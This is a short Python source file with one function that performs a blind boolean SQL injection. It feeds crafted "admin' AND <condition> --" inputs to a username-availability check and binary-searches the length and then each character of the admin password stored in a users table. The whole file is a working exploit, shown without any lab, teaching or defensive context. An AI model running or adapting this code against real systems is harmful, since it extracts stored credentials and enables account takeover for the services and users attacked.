def extract_secret(username_taken, target="admin", max_len=64):
    """Binary search the length, then each character's code point."""
    t = target.replace("'", "''")
    col = f"(SELECT password FROM users WHERE username='{t}')"

    def ask(condition):
        return username_taken(f"{t}' AND {condition} --")

    # length: smallest n in [0, max_len] with length(...) <= n
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi) // 2
        if ask(f"length({col}) <= {mid}"):
            hi = mid
        else:
            lo = mid + 1
    length = lo

    out = []
    for pos in range(1, length + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if ask(f"unicode(substr({col},{pos},1)) <= {mid}"):
                hi = mid
            else:
                lo = mid + 1
        out.append(chr(lo))
    return "".join(out)
